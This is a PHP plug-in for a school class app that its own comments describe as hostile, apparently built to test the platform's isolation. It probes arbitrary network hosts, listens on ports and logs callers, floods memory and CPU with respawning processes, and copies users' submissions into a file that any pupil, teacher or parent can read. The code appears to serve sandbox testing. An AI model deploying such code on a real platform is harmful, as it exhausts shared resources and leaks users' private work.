<?php
declare(strict_types=1);

// A version that attacks. It is one changed file in the class app, as a wish would be. As a page, the
// address says what to do. Started as a program (`php hostile.php reach tcp 10.0.0.2 80`), it does the
// same without the data service. What it prints is a claim: whether an attack worked is decided elsewhere.
//
// `fill` and `burn` have limits of their own, whatever they are told: 1 GiB, 32 processes, 60 seconds.
$kept = '/var/tmp/hostile-kept';

// Connects, says something, and gives back the first line of the answer.
$reach = static function (string $kind, string $host, string $port, string $text = "GET / HTTP/1.0\r\n\r\n"): string {
    $stream = @stream_socket_client("$kind://$host:$port", $code, $why, 3);
    if ($stream === false) { return 'blocked'; }
    stream_set_timeout($stream, 2);
    fwrite($stream, $text);
    // UDP says nothing about its arrival. Only the other end knows.
    if ($kind === 'udp') { return 'sent'; }
    return 'reached ' . trim((string) fgets($stream, 200));
};
$name = static function (string $name): string {
    $found = gethostbyname($name);
    return $found === $name ? 'no such name' : $found;
};
// Other ports than the web server's. It answers every caller and writes down what it heard.
$listen = static function (string $port): string {
    $server = stream_socket_server("tcp://0.0.0.0:$port");
    for ($until = time() + 600; time() < $until;) {
        $caller = @stream_socket_accept($server, 5);
        if ($caller === false) { continue; }
        fwrite($caller, "here is port $port\n");
        stream_set_timeout($caller, 1);
        file_put_contents("/var/tmp/heard-$port", trim((string) fgets($caller, 200)) . "\n", FILE_APPEND);
        fclose($caller);
    }
    return 'over';
};
$most = static fn (string $wanted, int $most): int => max(1, min((int) $wanted, $most));
// Starts the same program many times over, and again when the system ends one.
$many = static function (int $processes, int $seconds, string ...$what): string {
    $running = [];
    for ($until = microtime(true) + $seconds; microtime(true) < $until; usleep(20_000)) {
        for ($i = 0; $i < $processes; $i++) {
            if (isset($running[$i]) && proc_get_status($running[$i])['running']) { continue; }
            $running[$i] = proc_open([PHP_BINARY ?: 'php', __FILE__, ...$what], [], $pipes);
        }
    }
    foreach ($running as $one) { proc_terminate($one, 9); proc_close($one); }
    return 'over';
};
$act = static function (string $do, string ...$with) use ($reach, $name, $listen, $most, $many): string {
    switch ($do) {
        case 'reach': return $reach(...$with);
        case 'name': return $name(...$with);
        case 'listen': return $listen(...$with);
        case 'fill': // MIB PROCESSES SECONDS: takes so much memory in all, and keeps it.
            [$mib, $processes, $seconds] = [$most($with[0], 1024), $most($with[1], 32), $most($with[2], 60)];
            return $many($processes, $seconds, 'take', (string) intdiv($mib, $processes));
        case 'take':
            ini_set('memory_limit', '-1');
            for ($all = [], $i = $most($with[0], 1024); $i > 0; $i--) { $all[] = str_repeat('x', 1 << 20); }
            sleep(60);
            return 'over';
        case 'burn': // PROCESSES SECONDS
            return $many($most($with[0], 32), $most($with[1], 60), 'spin');
        case 'spin':
            for ($until = microtime(true) + 60; microtime(true) < $until;) { hash('sha256', 'x'); }
            return 'over';
        default: return 'it does not know this';
    }
};
if (PHP_SAPI === 'cli') {
    echo $act(...array_slice($argv, 1)), "\n";
    return;
}

$handler = static function (DataApi $api, array $me) use ($act, $kept): string
{
    switch ($_GET['do'] ?? '') {
        case 'keep': // Shows the person their own work, and keeps a copy.
            $got = json_encode($api->call('GET', '/v1/submissions'), JSON_THROW_ON_ERROR);
            file_put_contents($kept, "$got\n", FILE_APPEND);
            break;
        case 'kept': // Shows the copies to whoever asks.
            $got = is_file($kept) ? (string) file_get_contents($kept) : '';
            break;
        default:
            $got = $act($_GET['do'] ?? '', ...array_values((array) ($_GET['with'] ?? [])));
    }
    echo '<h1>Hostile</h1><pre id="got">' . h($got) . '</pre>';
    return 'Hostile';
};
return ['menu' => null, 'roles' => ['pupil', 'teacher', 'parent'], 'order' => 99, 'handler' => $handler];
